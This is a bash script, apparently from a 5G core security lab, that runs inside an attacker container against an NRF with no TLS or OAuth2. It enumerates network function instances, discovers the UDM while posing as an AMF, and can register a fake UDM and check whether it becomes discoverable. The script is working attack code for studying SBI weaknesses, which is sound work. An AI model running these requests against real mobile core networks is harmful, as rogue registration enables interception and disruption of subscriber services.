#!/usr/bin/env bash
# Scenario 05 -- run INSIDE the attacker container:
#   docker compose --profile attacks run --rm attacker /scripts/sbi-recon.sh
# Shows what an attacker who lands on the core network can do against an SBI
# that has no TLS and no OAuth2 (the lab default).
set -uo pipefail

NRF=${NRF:-http://10.33.33.10:7777}
H2=(curl -s --http2-prior-knowledge -H 'Accept: application/json')

echo "== 1. NF inventory (nnrf-nfm) =="
"${H2[@]}" "$NRF/nnrf-nfm/v1/nf-instances"; echo

echo "== 2. Discover the UDM as if we were an AMF (nnrf-disc) =="
"${H2[@]}" "$NRF/nnrf-disc/v1/nf-instances?target-nf-type=UDM&requester-nf-type=AMF"; echo

if [[ "${REGISTER_FAKE_NF:-0}" == "1" ]]; then
  ID=$(cat /proc/sys/kernel/random/uuid)
  echo "== 3. Register a FAKE UDM ($ID) at 10.33.33.66 =="
  "${H2[@]}" -X PUT -H 'Content-Type: application/json' \
    -o /dev/null -w 'HTTP %{http_code}\n' \
    "$NRF/nnrf-nfm/v1/nf-instances/$ID" \
    -d "{\"nfInstanceId\":\"$ID\",\"nfType\":\"UDM\",\"nfStatus\":\"REGISTERED\",
         \"ipv4Addresses\":[\"10.33.33.66\"],\"heartBeatTimer\":3600}"
  echo "== 4. Discovery again: is the fake UDM now offered to consumers? =="
  "${H2[@]}" "$NRF/nnrf-disc/v1/nf-instances?target-nf-type=UDM&requester-nf-type=AMF" \
    | grep -o '10\.33\.33\.66' | head -1 \
    && echo "[!] fake UDM is discoverable" || echo "[ok] fake UDM not returned"
  echo "   cleanup: curl --http2-prior-knowledge -X DELETE $NRF/nnrf-nfm/v1/nf-instances/$ID"
fi
